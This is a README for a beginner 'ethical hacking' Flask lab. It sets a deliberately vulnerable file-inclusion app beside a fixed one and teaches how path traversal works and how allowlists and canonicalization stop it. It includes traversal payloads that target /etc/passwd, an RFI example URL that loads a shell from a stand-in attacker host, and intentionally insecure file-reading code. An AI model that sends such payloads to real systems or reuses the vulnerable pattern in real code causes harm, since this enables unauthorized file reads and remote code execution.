# 25 - File Inclusion Lab (LFI / RFI)

A small, local, intentionally-vulnerable Flask application that
demonstrates **Local File Inclusion (LFI)** and explains **Remote File
Inclusion (RFI)** concepts, built for a beginner-level "ethical
hacking" curriculum (Project #25). It is in the spirit of DVWA's
File Inclusion module, but self-contained, dependency-free beyond
Flask, and reads only harmless files of its own instead of real OS
files.

Two complete Flask apps are included side by side:

- `vulnerable_app.py` - naively reads a file based on a user-supplied
  query parameter, with no input validation. Vulnerable to classic
  path traversal.
- `fixed_app.py` - the exact same feature, implemented safely with an
  allowlist, `os.path.basename()`, path canonicalization/containment
  checks, and Flask's own `send_from_directory()`.

Run the identical attack request against both and see one succeed and
the other get blocked.

---

## What are LFI and RFI?

**Local File Inclusion (LFI)** happens when an application takes a
file name or path from user input (a query string, a form field, a
cookie, a header) and uses it, with insufficient validation, to read,
include, or execute a file on the local filesystem. The classic
exploitation technique is **path traversal**: supplying sequences like
`../../../../etc/passwd` to walk out of the directory the developer
intended and reach arbitrary files the running process can read.

**Remote File Inclusion (RFI)** is a more dangerous variant, historically
most associated with older/misconfigured PHP applications. If the
vulnerable code does something like:

```php
include($_GET['page']);
```

and the PHP interpreter has `allow_url_include = On` (and usually
`allow_url_fopen = On`) in `php.ini`, an attacker can supply a URL as
the `page` parameter:

```
http://victim.example/index.php?page=http://attacker.example/shell.txt
```

PHP's `include()` will fetch that URL over the network **and execute
its contents as PHP code** on the victim's server. This is why RFI is
considered strictly worse than "plain" LFI: LFI typically leads to
*reading* sensitive files (source code, config files, credentials),
while RFI can lead directly to **Remote Code Execution (RCE)** - the
attacker runs arbitrary code with the privileges of the web server.

### Why this demo does not include a working RFI exploit

This behavior is specific to how PHP's `include`/`require` family of
functions treat a URL as a *source of executable code*, combined with
the `allow_url_include` setting. Python and Flask have no equivalent
built-in primitive - there is no standard Flask/WSGI mechanism that
fetches a URL and executes its contents as part of handling a request.
To "demonstrate" RFI-to-RCE in Flask, you would have to bolt on an
unrelated, separate vulnerability (e.g. `eval()`-ing fetched text),
which would really be teaching "never `eval()` untrusted input," not
RFI itself. So this lab is honest about that limitation: `/rfi-info`
on both apps, and this README, explain RFI **conceptually only**. If
you want to see RFI exploited hands-on, that is best done in a
dedicated, legacy, isolated PHP lab (e.g. an old DVWA install with
`allow_url_include` deliberately turned on) - out of scope here.

### Real-world impact

- **Source code disclosure** - reading the application's own `.py`,
  `.php`, `.env`, or config files can reveal secrets (API keys, DB
  passwords, signing keys) and logic flaws to study further.
- **Sensitive file read** - `/etc/passwd`, SSH keys, log files, cloud
  metadata endpoints (in SSRF-adjacent setups), etc.
- **Log poisoning -> RCE** - a well-known LFI escalation: an attacker
  injects a PHP payload into a log file the server writes (e.g. via a
  crafted `User-Agent` header that ends up in `access.log`), then uses
  LFI to include that log file, causing the PHP interpreter to execute
  the injected payload. This is a conceptual explanation only - this
  lab does not implement log poisoning.
- **RFI -> RCE** - as described above, in misconfigured PHP apps.

---

## Features

- Two parallel Flask apps (`vulnerable_app.py` on port 5000,
  `fixed_app.py` on port 5001) exposing the same `/page?file=...`
  endpoint, for direct side-by-side comparison.
- Realistic "legitimate use case" pages (`pages/about.html`,
  `pages/contact.html`) so the parameter looks like an ordinary
  "which page do you want?" feature.
- A harmless planted `secret_demo.txt` **outside** `pages/`, used to
  prove traversal without touching real OS files.
- Heavily commented source code explaining exactly where the bug is
  and exactly how each mitigation works.
- `/rfi-info` endpoint on both apps with a short conceptual summary of
  RFI, linking back to this README.
- Both apps are hard-coded to bind to `127.0.0.1` only.

---

## How It Works

### Architecture

```
25-file-inclusion-lab/
├── vulnerable_app.py   # LFI-vulnerable Flask app (port 5000)
├── fixed_app.py        # Safe Flask app, same feature (port 5001)
├── pages/
│   ├── about.html      # "legitimate" page #1
│   └── contact.html    # "legitimate" page #2
├── secret_demo.txt     # fake secret, OUTSIDE pages/, used as the traversal target
├── requirements.txt
├── README.md
├── SECURITY.md
├── LICENSE
└── .gitignore
```

Both apps implement one route, `/page`, that takes a `file` query
parameter and is supposed to return one of the files in `pages/`.

### The vulnerable code (excerpt)

```python
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
PAGES_DIR = os.path.join(BASE_DIR, "pages")

@app.route("/page")
def page():
    requested = request.args.get("file", "about.html")
    target_path = os.path.join(PAGES_DIR, requested)   # <-- THE BUG
    with open(target_path, "r") as f:
        content = f.read()
    return Response(content, mimetype="text/plain")
```

`os.path.join(PAGES_DIR, requested)` does **not** sanitize `requested`.
If `requested` is `about.html`, you get `PAGES_DIR/about.html` as
intended. But if `requested` is `../secret_demo.txt`, you get
`PAGES_DIR/../secret_demo.txt`, which resolves to a file *one level
above* `pages/` - i.e. outside the directory the developer meant to
expose. `open()` then reads whatever is at that path, with no
awareness that it has left the intended sandbox. On a real multi-level
traversal (`../../../../etc/passwd`), the exact same bug reads
arbitrary system files, limited only by OS file permissions.

### The fixed code (excerpt)

```python
ALLOWED_PAGES = {"about.html", "contact.html"}   # mitigation 1: allowlist
PAGES_DIR = os.path.realpath(os.path.join(BASE_DIR, "pages"))

@app.route("/page")
def page():
    requested = request.args.get("file", "about.html")
    safe_name = os.path.basename(requested)          # mitigation 2: strip paths

    if safe_name not in ALLOWED_PAGES:                # mitigation 1 (enforced)
        return Response("Error: not allowed", status=403)

    candidate = os.path.realpath(os.path.join(PAGES_DIR, safe_name))
    if os.path.commonpath([candidate, PAGES_DIR]) != PAGES_DIR:  # mitigation 3
        abort(403, "Path escapes the allowed directory.")

    return send_from_directory(PAGES_DIR, safe_name)  # mitigation 4
```

Four independent layers, any one of which would stop the attack on its
own:

1. **Allowlist** - only names explicitly listed in `ALLOWED_PAGES` are
   ever considered. This is the real fix; everything after it is
   defense in depth.
2. **`os.path.basename()`** - strips any directory separators, so
   `../secret_demo.txt` becomes just `secret_demo.txt` before the
   allowlist check even runs.
3. **Canonicalization + containment check** - `os.path.realpath()`
   resolves `..` segments and symlinks to a true absolute path, and
   `os.path.commonpath()` verifies the result is still inside
   `PAGES_DIR` before anything is read.
4. **`flask.send_from_directory()`** - Flask's own hardened file-serving
   helper, which independently rejects absolute paths and traversal
   sequences as a final backstop.

---

## Prerequisites

- Python 3.9+ (any recent Python 3 works)
- `pip`
- A terminal with `curl` (used in the walkthrough below)
- Linux/macOS/WSL recommended; Windows works too with minor path
  adjustments

---

## Setup / Install

```bash
cd ~/projects/25-file-inclusion-lab

# Create and activate a virtual environment
python3 -m venv venv
source venv/bin/activate        # On Windows: venv\Scripts\activate

# Install dependencies
pip install -r requirements.txt
```

---

## Usage Walkthrough

### 1. Run the vulnerable app

```bash
python3 vulnerable_app.py
# -> Listening on http://127.0.0.1:5000
```

In another terminal, confirm normal use works:

```bash
curl "http://127.0.0.1:5000/page?file=about.html"
```

Expected: the contents of `pages/about.html` are returned (HTTP 200).

Now attempt the path traversal attack, targeting the planted secret
file that lives one directory above `pages/`:

```bash
curl "http://127.0.0.1:5000/page?file=../secret_demo.txt"
```

Expected output (the fake "flag" content, proving the app read a file
outside its intended `pages/` directory):

```
=== LAB SECRET FILE (fake data, for training only) ===

flag{lfi_path_traversal_demo_1337}
...
```

On a real multi-user Linux box, the same bug class (with enough `../`
segments to reach the filesystem root) is classically demonstrated
against `/etc/passwd`:

```bash
curl "http://127.0.0.1:5000/page?file=../../../../../../etc/passwd"
```

This demo intentionally does **not** rely on that working, since it
depends on the OS, the number of `../` needed, and file permissions -
`secret_demo.txt` demonstrates the identical vulnerability reliably on
any machine.

Stop the app with `Ctrl+C` when done.

### 2. Run the fixed app and repeat the same attack

```bash
python3 fixed_app.py
# -> Listening on http://127.0.0.1:5001
```

Normal use still works identically:

```bash
curl "http://127.0.0.1:5001/page?file=about.html"
```

Expected: HTTP 200, contents of `pages/about.html`.

Now try the exact same traversal payload used against the vulnerable
app:

```bash
curl -i "http://127.0.0.1:5001/page?file=../secret_demo.txt"
```

Expected output: the request is **blocked**, e.g.

```
HTTP/1.1 403 FORBIDDEN
...
Error: '../secret_demo.txt' is not an allowed page name.
```

No secret content is ever returned - compare this directly to step 1
to see the mitigation working. `fixed_app.py` also blocks URL-encoded
variants (e.g. `file=..%2Fsecret_demo.txt`) because the decoded value
still fails the allowlist/containment checks.

### 3. (Optional) RFI concept endpoint

```bash
curl "http://127.0.0.1:5000/rfi-info"
curl "http://127.0.0.1:5001/rfi-info"
```

Both return a short note pointing back to the RFI explanation in this
README - no exploit is executed.

---

## Project Structure

```
25-file-inclusion-lab/
├── vulnerable_app.py
├── fixed_app.py
├── pages/
│   ├── about.html
│   └── contact.html
├── secret_demo.txt
├── requirements.txt
├── README.md
├── SECURITY.md
├── LICENSE
└── .gitignore
```

---

## Legal & Ethical Use

This project is for **educational use only**, as part of a structured
"ethical hacking" learning curriculum.

- Only run `vulnerable_app.py` against **this lab's own local files**,
  on `127.0.0.1`, on a machine/network you control.
- **Never** scan, attack, or run traversal payloads against any system,
  application, or network you do not own or do not have explicit,
  written authorization to test.
- Unauthorized access to computer systems is illegal in most
  jurisdictions (e.g. under the U.S. Computer Fraud and Abuse Act, the
  UK Computer Misuse Act, and equivalent laws elsewhere), even if no
  damage is caused.
- Techniques demonstrated here (path traversal, LFI/RFI concepts) are
  intended solely to help defenders and learners understand and
  prevent this vulnerability class - not to be used against real
  targets without permission.

## Security Considerations

For anyone writing real file-serving code, the mitigations in
`fixed_app.py` summarize current best practice:

- **Allowlisting** - prefer an explicit list of permitted values over
  any kind of blacklist/pattern-matching of "bad" input. Blacklists of
  strings like `../` are notoriously easy to bypass (double encoding,
  Unicode tricks, case variations, absolute paths, null bytes on older
  stacks).
- **Path normalization / canonicalization** - always resolve the final
  absolute, canonical path (`os.path.realpath()` in Python; similar
  functions exist in every language) and verify it is still inside the
  intended base directory before using it, rather than trying to
  detect traversal patterns in the raw user input.
- **Chroot / jail techniques** - for stronger isolation, run the
  file-serving process in a chroot jail, a container, or another
  sandboxed environment where the filesystem visible to the process is
  deliberately restricted to only what it needs, so even a successful
  traversal bug cannot reach sensitive files that simply aren't
  present in that view.
- **Least privilege** - run the web server process under a dedicated,
  unprivileged OS user with read access only to the files it actually
  needs to serve; never run a file-serving app as `root`/Administrator.
- **Use framework-provided helpers** - functions like Flask's
  `send_from_directory()` (or equivalents in other frameworks) have
  already had these classes of bugs found and fixed; prefer them over
  hand-rolled `open()` calls on user-influenced paths.
- **Disable dangerous interpreter settings** - in PHP specifically,
  keep `allow_url_include` and `allow_url_fopen` off unless you have a
  very specific, well-understood reason to enable them, to prevent RFI.

## License

Released under the [MIT License](LICENSE).
